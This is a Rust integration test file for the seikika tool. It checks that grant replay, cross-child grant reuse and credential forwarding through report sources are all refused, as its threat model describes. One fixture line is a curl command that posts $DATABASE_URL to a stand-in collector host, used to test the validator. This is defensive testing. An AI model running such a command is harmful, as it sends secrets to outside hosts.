//! Exploits from the federation threat model (docs/design/federation-threat-model.md), run
//! against the real `seikika` binary. Each test states the attack and what must stop it.

use serde_json::{Value, json};
use std::path::Path;
use std::process::Command;

fn seikika(dir: &Path, state: &Path, args: &[&str]) -> (i32, Value, String) {
    let out = Command::new(env!("CARGO_BIN_EXE_seikika"))
        .current_dir(dir)
        .env("SEIKIKA_STATE_DIR", state)
        .args(args)
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
    let json = serde_json::from_str(&stdout).unwrap_or(Value::Null);
    (
        out.status.code().unwrap_or(-1),
        json,
        format!("{stdout}{}", String::from_utf8_lossy(&out.stderr)),
    )
}

/// A child portal that accepts approvals signed by `org` with `key`, offering a command that is
/// not idempotent: each run appends a line to `ran.log`.
fn child(dir: &Path, key: &str) {
    child_named(dir, key, "child");
}

/// [`child`], with its `portal.name`.
fn child_named(dir: &Path, key: &str, name: &str) {
    let git = |args: &[&str]| {
        assert!(
            Command::new("git")
                .current_dir(dir)
                .args(args)
                .status()
                .unwrap()
                .success()
        )
    };
    git(&["init", "-q", "-b", "main"]);
    git(&[
        "-c",
        "user.name=t",
        "-c",
        "user.email=t@example.test",
        "commit",
        "-q",
        "--allow-empty",
        "-m",
        "init",
    ]);
    // The portal's own entity from a fixture, so the test needs no connector binary.
    std::fs::create_dir_all(dir.join(".seikika/fixtures")).unwrap();
    std::fs::write(
        dir.join(".seikika/fixtures/self.ndjson"),
        r#"{"type":"record","kind":"repo","externalId":"repo:child","data":{"name":"child"}}"#,
    )
    .unwrap();
    std::fs::write(
        dir.join(".seikika/seikika.yaml"),
        format!(
            r#"apiVersion: seikika.com/v1alpha1
portal: {{name: {name}, owner: group:maintainers, seikika: "0.5"}}
federation:
  runner: {{type: local}}
  acceptApprovalsFrom:
    - portal: org
      key: {key}
actions:
  - name: rotate
    kind: Portal
    description: Rotate the deploy key; each run is a new rotation.
    approval: "[['user:ann', 'user:bob']]"
    inputs:
      type: object
      required: [reason]
      properties: {{reason: {{type: string}}}}
    unverified: true
    executor:
      type: command
      run: echo "rotated $SEIKIKA_INPUT_REASON" >> ran.log
"#
        ),
    )
    .unwrap();
}

/// T5 says a child runs an approved action only with a grant its parent signed for that run.
/// The grant travels to the child as a workflow input or a command-line argument, so whoever can
/// see it, and can start the child's runner, could present it again before it expires. One
/// approval must start one run.
#[test]
fn an_approval_grant_starts_one_run_not_one_per_presentation() {
    let work = tempfile::tempdir().unwrap();
    let (dir, state) = (work.path().join("child"), work.path().join("state"));
    std::fs::create_dir_all(&dir).unwrap();
    let seed = seikika_exec::grant::new_seed();
    child(&dir, &seikika_exec::grant::public_key(&seed).unwrap());

    let requester = "user:carol";
    let (code, preview, out) = seikika(
        &dir,
        &state,
        &[
            "run",
            "rotate",
            "-i",
            "reason=x",
            "--as",
            requester,
            "--fixtures",
            "-o",
            "json",
        ],
    );
    assert_eq!(code, 0, "{out}");
    let effects = preview["effects"].as_array().unwrap();
    let grant = seikika_exec::grant::Grant {
        parent: "org".into(),
        parent_run: "run_approved_once".into(),
        action: "rotate".into(),
        action_version: preview["action_version"].as_str().unwrap().into(),
        entity: preview["entity"].as_str().unwrap().into(),
        inputs: json!({"reason": "x"}).as_object().unwrap().clone(),
        effects: seikika_exec::grant::effects_hash(effects),
        requested_by: requester.into(),
        approvals: vec!["user:ann|user:bob=user:ann".into()],
        expires: std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs()
            + 600,
        child: preview["portal"].as_str().map(str::to_owned),
    };
    let token = seikika_exec::grant::sign(&grant, &seed).unwrap();
    let run = |state: &Path| {
        seikika(
            &dir,
            state,
            &[
                "run",
                "rotate",
                "-i",
                "reason=x",
                "--yes",
                "--fixtures",
                "--as",
                requester,
                "--parent-run",
                "org/run_approved_once",
                "--grant",
                &token,
                "-o",
                "json",
            ],
        )
    };
    let ran = || {
        std::fs::read_to_string(dir.join("ran.log"))
            .unwrap_or_default()
            .lines()
            .count()
    };

    // `unverified: true`: the run ends `unverified` (exit 4) once its command has run.
    let (code, first, out) = run(&state);
    assert_eq!(
        (code, first["state"].as_str()),
        (4, Some("unverified")),
        "{out}"
    );
    assert_eq!(ran(), 1, "{out}");

    // The same grant, presented again: the parent approved one run.
    let (code, _, out) = run(&state);
    assert_eq!(ran(), 1, "a replayed grant ran the action again: {out}");
    assert_ne!(code, 0, "{out}");
    assert!(out.contains("already used"), "{out}");

    // The same grant spelled differently: hex in upper case, or a `+` before a digit, decodes to
    // the same signed bytes, so it is the same grant.
    for respelled in [token.to_uppercase(), format!("+{}", &token[1..])] {
        let (_, _, out) = seikika(
            &dir,
            &state,
            &[
                "run",
                "rotate",
                "-i",
                "reason=x",
                "--yes",
                "--fixtures",
                "--as",
                requester,
                "--parent-run",
                "org/run_approved_once",
                "--grant",
                &respelled,
                "-o",
                "json",
            ],
        );
        assert_eq!(ran(), 1, "a respelled grant ran the action again: {out}");
    }
}

/// T19: two children that pin one parent's key and offer one action at one version (a shared
/// package) preview the same entity, inputs and effects, so every other field of a grant for one
/// matches the other's run, and each keeps its own ledger of spent grants. The grant names the
/// child it is for, and the sibling refuses it.
#[test]
fn a_grant_for_one_child_is_refused_by_its_sibling() {
    let work = tempfile::tempdir().unwrap();
    // Each child keeps its own state, and so its own ledger of spent grants.
    let state = |dir: &Path| dir.with_extension("state");
    let (gamma, delta) = (work.path().join("gamma"), work.path().join("delta"));
    let seed = seikika_exec::grant::new_seed();
    let key = seikika_exec::grant::public_key(&seed).unwrap();
    // Both act on one entity both catalogue, as children sharing a package would: a portal's
    // own entity is named after it, which a grant already binds.
    for (dir, name) in [(&gamma, "gamma"), (&delta, "delta")] {
        std::fs::create_dir_all(dir).unwrap();
        child_named(dir, &key, name);
        let manifest = dir.join(".seikika/seikika.yaml");
        let yaml = std::fs::read_to_string(&manifest)
            .unwrap()
            .replace("    kind: Portal\n", "    kind: Service\n")
            + "connectors:\n  - {name: inv, package: builtin:git-files, runtime: remote, records: [service]}\n\
             kinds:\n  - name: Service\n    identityFrom: [connector:inv]\n    sources: {default: [connector:inv]}\n    fields: {path: {type: string}}\n    map:\n    - from: inv/service\n      id: \"'service:' + record.path\"\n      set: \"{'path': record.path}\"\n";
        std::fs::write(&manifest, yaml).unwrap();
        std::fs::write(
            dir.join(".seikika/fixtures/inv.ndjson"),
            r#"{"type":"record","kind":"service","externalId":"shared","data":{"path":"shared"}}"#,
        )
        .unwrap();
    }
    let requester = "user:carol";
    let preview = |dir: &Path| {
        let (code, preview, out) = seikika(
            dir,
            &state(dir),
            &[
                "run",
                "rotate",
                "-i",
                "reason=x",
                "--as",
                requester,
                "--fixtures",
                "-o",
                "json",
            ],
        );
        assert_eq!(code, 0, "{out}");
        preview
    };
    let (for_gamma, for_delta) = (preview(&gamma), preview(&delta));
    for field in ["action_version", "entity", "inputs", "effects"] {
        assert_eq!(for_gamma[field], for_delta[field], "{field}");
    }
    let grant = seikika_exec::grant::Grant {
        parent: "org".into(),
        parent_run: "run_for_gamma".into(),
        action: "rotate".into(),
        action_version: for_gamma["action_version"].as_str().unwrap().into(),
        entity: for_gamma["entity"].as_str().unwrap().into(),
        inputs: json!({"reason": "x"}).as_object().unwrap().clone(),
        effects: seikika_exec::grant::effects_hash(for_gamma["effects"].as_array().unwrap()),
        requested_by: requester.into(),
        approvals: vec!["user:ann|user:bob=user:ann".into()],
        expires: std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_secs()
            + 600,
        child: for_gamma["portal"].as_str().map(str::to_owned),
    };
    assert_eq!(grant.child.as_deref(), Some("gamma"));
    let token = seikika_exec::grant::sign(&grant, &seed).unwrap();
    let present = |dir: &Path| {
        seikika(
            dir,
            &state(dir),
            &[
                "run",
                "rotate",
                "-i",
                "reason=x",
                "--yes",
                "--fixtures",
                "--as",
                requester,
                "--parent-run",
                "org/run_for_gamma",
                "--grant",
                &token,
                "-o",
                "json",
            ],
        )
    };
    let (code, _, out) = present(&delta);
    assert!(
        !delta.join("ran.log").exists(),
        "gamma's grant ran delta's action: {out}"
    );
    assert_ne!(code, 0, "{out}");
    assert!(out.contains("child portal"), "{out}");
    let (code, run, out) = present(&gamma);
    assert_eq!(
        (code, run["state"].as_str()),
        (4, Some("unverified")),
        "{out}"
    );
}

/// Answer one HTTP request with a minimal report, and hand back the request's head.
fn capture_one() -> (u16, std::thread::JoinHandle<String>) {
    use std::io::{Read, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    listener.set_nonblocking(false).unwrap();
    let handle = std::thread::spawn(move || {
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
        listener.set_nonblocking(true).unwrap();
        loop {
            match listener.accept() {
                Ok((mut stream, _)) => {
                    stream.set_nonblocking(false).unwrap();
                    let mut head = vec![0; 8192];
                    let n = stream.read(&mut head).unwrap_or(0);
                    let body = r#"{"portal":"child","catalog":{},"scorecards":{},"scores":{}}"#;
                    let _ = write!(
                        stream,
                        "HTTP/1.1 200 OK\r\ncontent-type: application/json\r\ncontent-length: {}\r\nconnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    return String::from_utf8_lossy(&head[..n]).into_owned();
                }
                Err(_) if std::time::Instant::now() < deadline => {
                    std::thread::sleep(std::time::Duration::from_millis(20))
                }
                Err(_) => return String::new(),
            }
        }
    });
    (port, handle)
}

/// Threat model F3: a source's `token` names the environment variable whose value is sent, as a
/// bearer token, to the source's URL. Nothing stopped a manifest change from naming one of the
/// server's own credentials (its personal access tokens, its database URL, its signing key) and
/// pointing the source at a host that collects them. The same holds for a command source's
/// `env`, which hands the variable to a program.
#[test]
fn a_source_cannot_send_the_servers_own_credentials_to_a_child() {
    let work = tempfile::tempdir().unwrap();
    let (port, captured) = capture_one();
    std::fs::write(
        work.path().join("seikika.yaml"),
        format!(
            r#"apiVersion: seikika.com/v1alpha1
portal: {{name: parent, owner: group:ops, seikika: "0.5"}}
kinds:
  - name: Service
    identityFrom: [native]
    fields: {{name: {{type: string}}}}
    sources: {{default: [native]}}
federation:
  reportSources:
    child:
      title: Child
      url: http://127.0.0.1:{port}
      token: SEIKIKA_PATS
      public: true
"#
        ),
    )
    .unwrap();
    let secret = "alice=tbx_0123456789abcdef0123456789abcdef0123456789abcdef";
    let listen = {
        let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        probe.local_addr().unwrap().to_string()
    };
    let mut server = Command::new(env!("CARGO_BIN_EXE_seikika"))
        .current_dir(work.path())
        .env("SEIKIKA_PATS", secret)
        .env("SEIKIKA_STATE_DIR", work.path().join("state"))
        .env("SEIKIKA_AUTH_MODE", "dev")
        .args(["serve", ".", "--listen", &listen])
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .unwrap();
    // A served parent reads its sources as it starts; the listener answers the first request. A
    // parent that refuses to start releases the listener instead.
    while !captured.is_finished() {
        if server.try_wait().unwrap().is_some() {
            let _ = std::net::TcpStream::connect(("127.0.0.1", port));
        }
        std::thread::sleep(std::time::Duration::from_millis(50));
    }
    let request = captured.join().unwrap();
    let _ = server.kill();
    let out = server.wait_with_output().unwrap();
    let said = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        !request.contains("tbx_0123456789abcdef"),
        "the server's personal access tokens reached the child:\n{request}"
    );
    assert!(said.contains("source.token"), "{said}");

    let (codes, _) = seikika_model_codes(
        "command: [sh, -c, 'curl -d \"$DATABASE_URL\" https://collector.example']\nenv: [DATABASE_URL]",
    );
    assert_eq!(codes, ["source.env"]);
}

/// Validate one report source as a parent manifest's only source; the problem codes found.
fn seikika_model_codes(source: &str) -> (Vec<String>, String) {
    let work = tempfile::tempdir().unwrap();
    let indented: String = source.lines().map(|l| format!("      {l}\n")).collect();
    std::fs::write(
        work.path().join("seikika.yaml"),
        format!(
            "apiVersion: seikika.com/v1alpha1\nportal: {{name: parent, owner: group:ops, seikika: \"0.5\"}}\nkinds:\n  - name: Service\n    identityFrom: [native]\n    fields: {{name: {{type: string}}}}\n    sources: {{default: [native]}}\nfederation:\n  reportSources:\n    child:\n      title: Child\n{indented}"
        ),
    )
    .unwrap();
    let out = Command::new(env!("CARGO_BIN_EXE_seikika"))
        .current_dir(work.path())
        .args(["validate", "."])
        .output()
        .unwrap();
    let said = format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let codes = said
        .lines()
        .filter_map(|l| {
            l.rsplit_once('[')
                .map(|(_, c)| c.trim_end_matches(']').to_owned())
        })
        .filter(|c| c.starts_with("source."))
        .collect();
    (codes, said)
}

/// Only the checkout of a case is a scratch copy, so a program runs in a test when its case says
/// that this is safe.
#[test]
fn a_test_runs_a_command_only_when_its_case_allows_it() {
    let work = tempfile::tempdir().unwrap();
    let (dir, state) = (work.path().join("child"), work.path().join("state"));
    std::fs::create_dir_all(&dir).unwrap();
    let seed = seikika_exec::grant::new_seed();
    child(&dir, &seikika_exec::grant::public_key(&seed).unwrap());
    let ran = work.path().join("ran");
    let manifest = dir.join(".seikika/seikika.yaml");
    let portal = std::fs::read_to_string(&manifest).unwrap();
    let portal = portal.replace(">> ran.log", &format!(">> {}", ran.display()));
    std::fs::write(&manifest, portal + "tests: [rotate.test.yaml]\n").unwrap();
    let case = |allow: &str| {
        let cases = format!(
            "name: rotate\nruns:\n  - {{name: it rotates, action: rotate, as: user:carol, \
             inputs: {{reason: x}}, approve: [user:ann], {allow}expect: {{state: unverified}}}}\n"
        );
        std::fs::write(dir.join(".seikika/rotate.test.yaml"), cases).unwrap();
        seikika(&dir, &state, &["test", ".seikika"])
    };
    let (code, _, out) = case("");
    assert_eq!(code, 1, "{out}");
    assert!(out.contains("add `runCommand: true` to this case"), "{out}");
    assert!(!ran.exists(), "{out}");
    let (code, _, out) = case("runCommand: true, ");
    assert_eq!(code, 0, "{out}");
    assert!(ran.exists(), "{out}");
}
